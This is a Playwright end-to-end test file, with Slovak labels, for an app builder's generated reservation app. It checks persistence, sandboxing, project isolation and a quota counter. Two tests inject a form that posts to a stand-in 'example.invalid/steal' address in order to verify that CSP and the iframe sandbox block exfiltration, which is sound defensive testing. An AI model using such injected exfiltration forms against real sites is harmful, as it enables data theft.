import { mkdirSync } from 'node:fs';
import { dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { expect, test, type FrameLocator, type Page } from '@playwright/test';
import { RUNTIME_APP_FILES } from '../fixtures/runtimeApp';

/* P03: správanie vygenerovanej appky v náhľade a po publikovaní. Server: tests/fixtures/appRuntimeUiServer.ts. */
const WEB = 'http://localhost:3023';
const SHOTS = resolve(dirname(fileURLToPath(import.meta.url)), '../../screenshots-react');
const SIZES = [{ width: 1280, height: 800 }, { width: 390, height: 844 }];
declare global {
  interface Window { __forgeStore: typeof import('../../src/stores/useAppStore').useStore }
}
test.beforeAll(() => mkdirSync(SHOTS, { recursive: true }));

async function signIn(page: Page, user: string) {
  await page.goto(WEB + '/api/__test/session/' + user);
  await expect(page.locator('#homeInput')).toBeVisible({ timeout: 30_000 });
}
async function createProject(page: Page, title: string) {
  await page.evaluate(({ files, title }) => {
    const store = window.__forgeStore;
    store.getState().newProject();
    store.getState().stageTemplate({ title, files, followups: [] } as never);
    store.getState().approveStagedRun();
  }, { files: RUNTIME_APP_FILES, title });
}
async function openPreview(page: Page): Promise<FrameLocator> {
  const canvas = page.locator('.mtabs [data-view="canvas"]');
  if (await canvas.isVisible()) await canvas.click();
  await page.getByRole('button', { name: 'Spustiť náhľad' }).click();
  const frame = page.frameLocator('#previewFrame');
  await expect(frame.getByRole('heading', { name: 'Rezervácie' })).toBeVisible({ timeout: 30_000 });
  return frame;
}
async function reserve(app: FrameLocator | Page, name: string) {
  await app.getByLabel('Meno').fill(name);
  await app.getByRole('button', { name: 'Rezervovať' }).click();
}
const items = (app: FrameLocator | Page) => app.getByRole('list', { name: 'Zoznam rezervácií' }).getByRole('listitem');

for (const size of SIZES) {
  test(`náhľad ${size.width} px: formulár uloží dáta a prežijú každé obnovenie`, async ({ page }) => {
    await page.setViewportSize(size);
    await signIn(page, 'preview-' + size.width);
    await createProject(page, 'Rezervácie');
    const app = await openPreview(page);
    await expect(app.getByText('Úložisko: trvalé')).toBeVisible();
    await app.getByRole('button', { name: 'Rezervovať' }).click();
    await expect(app.getByRole('alert')).toHaveText('Zadaj meno.');
    await reserve(app, 'Jana');
    await expect(items(app)).toHaveText(['Jana']);

    await page.click('#refreshBtn');
    await expect(items(app)).toHaveText(['Jana']);
    await reserve(app, 'Peter');
    await app.getByRole('button', { name: 'Načítať appku znova' }).click();
    await expect(items(app)).toHaveText(['Jana', 'Peter']);

    expect(await page.evaluate(() => window.__forgeStore.getState().persistNow())).toBe(true);
    await page.reload();
    await expect(page.locator('#workspaceView')).toBeVisible({ timeout: 30_000 });
    await expect(items(await openPreview(page))).toHaveText(['Jana', 'Peter']);
    const sandbox = await page.locator('#previewFrame').getAttribute('sandbox');
    expect(sandbox).toBe('allow-scripts allow-forms');
    await page.screenshot({ path: `${SHOTS}/p03-nahlad-${size.width}.png` });
  });

  test(`publikovaná stránka ${size.width} px: submit formulára sa vykoná a nič sa neodošle`, async ({ page, request }) => {
    await page.setViewportSize(size);
    const published = await (await request.get(WEB + '/api/__test/published/publish-' + size.width)).json();
    expect(published.state).toBe('published');
    const response = await page.goto(published.url);
    const csp = response!.headers()['content-security-policy'];
    expect(csp).toContain('sandbox allow-scripts allow-forms;');
    expect(csp).toContain("form-action 'none'");
    await reserve(page, 'Eva');
    await expect(items(page)).toHaveText(['Eva']);

    // Natívny formulár s cieľom musí ostať zablokovaný aj s allow-forms.
    const requests: string[] = [];
    page.on('request', r => requests.push(r.url()));
    await page.evaluate(() => {
      const form = document.createElement('form');
      form.action = 'https://example.invalid/steal'; form.method = 'post';
      document.body.append(form); form.submit();
    });
    await page.waitForTimeout(300);
    expect(requests).toEqual([]);
    expect(page.url()).toBe(published.url);
    await page.screenshot({ path: `${SHOTS}/p03-publikovana-${size.width}.png` });
  });

  test(`zdieľaná stránka ${size.width} px: submit formulára sa vykoná a nič sa neodošle`, async ({ page }) => {
    await page.setViewportSize(size);
    await signIn(page, 'share-' + size.width);
    await createProject(page, 'Rezervácie');
    await openPreview(page);
    await page.click('#shareInstantBtn');
    await expect(page.locator('#shareUrlInput')).toHaveValue(/\/p\/sh_[a-z0-9]{10}$/);
    const url = await page.locator('#shareUrlInput').inputValue();

    const response = await page.goto(url);
    expect(response!.status()).toBe(200);
    expect(response!.headers()['content-security-policy']).toContain("form-action 'none'");
    await expect(page.locator('#client-preview-frame')).toHaveAttribute('sandbox', 'allow-scripts allow-forms');
    const app = page.frameLocator('#client-preview-frame');
    await app.getByRole('button', { name: 'Rezervovať' }).click();
    await expect(app.getByRole('alert')).toHaveText('Zadaj meno.');
    await reserve(app, 'Eva');
    await expect(items(app)).toHaveText(['Eva']);

    // Natívny formulár s cieľom musí ostať zablokovaný aj s allow-forms.
    const requests: string[] = [];
    page.on('request', r => requests.push(r.url()));
    await app.locator('body').evaluate(body => {
      const form = document.createElement('form');
      form.action = 'https://example.invalid/steal'; form.method = 'post';
      body.append(form); form.submit();
    });
    await page.waitForTimeout(300);
    expect(requests).toEqual([]);
    await expect(items(app)).toHaveText(['Eva']);
    await page.screenshot({ path: `${SHOTS}/p03-zdielana-${size.width}.png` });
  });
}

test('dva projekty si navzájom nevidia dáta', async ({ page }) => {
  await signIn(page, 'two-projects');
  await createProject(page, 'Prvý projekt');
  await reserve(await openPreview(page), 'Iba prvý');
  await expect(items(page.frameLocator('#previewFrame'))).toHaveText(['Iba prvý']);
  expect(await page.evaluate(() => window.__forgeStore.getState().persistNow())).toBe(true);

  await createProject(page, 'Druhý projekt');
  const second = await openPreview(page);
  await expect(items(second)).toHaveCount(0);
  await reserve(second, 'Iba druhý');
  await expect(items(second)).toHaveText(['Iba druhý']);
  expect(await page.evaluate(() => window.__forgeStore.getState().persistNow())).toBe(true);

  await page.getByRole('button', { name: /^Spotreba AI/ }).click();
  await page.getByRole('listitem').filter({ hasText: 'Prvý projekt' }).getByRole('button', { name: 'Otvoriť lokálne' }).click();
  await expect.poll(() => page.evaluate(() => window.__forgeStore.getState().projectTitle)).toBe('Prvý projekt');
  await page.click('#edPreviewBtn');
  await expect(items(await openPreview(page))).toHaveText(['Iba prvý']);
});

test('číslo limitu sa po dokončenej úprave obnoví samo', async ({ page }) => {
  await signIn(page, 'quota-user');
  await createProject(page, 'Rezervácie');
  await page.evaluate(() => {
    // Obnovenie pri návrate do okna by chybu zakrylo; test ho musí vylúčiť.
    const stop = (event: Event) => event.stopImmediatePropagation();
    window.addEventListener('focus', stop, true); document.addEventListener('visibilitychange', stop, true);
  });
  const quota = page.locator('.status-quota');
  await expect(quota).toContainText('10 / 10');
  const created = page.waitForResponse(r => r.request().method() === 'POST' && r.url() === WEB + '/api/agent/jobs');
  await page.fill('#promptInput', 'Uprav farbu tlačidla');
  await page.click('#sendBtn');
  expect((await created).status()).toBe(202);
  await expect(page.locator('.review-panel')).toBeVisible({ timeout: 40_000 });
  await expect(quota).toContainText('9 / 10');
  await expect(page.locator('.toast')).toHaveCount(0, { timeout: 15_000 }); // oznámenie prekrýva lištu na screenshote
  await page.screenshot({ path: `${SHOTS}/p03-limit-1280.png` });
  await page.setViewportSize(SIZES[1]);
  await page.screenshot({ path: `${SHOTS}/p03-limit-390.png` });
});
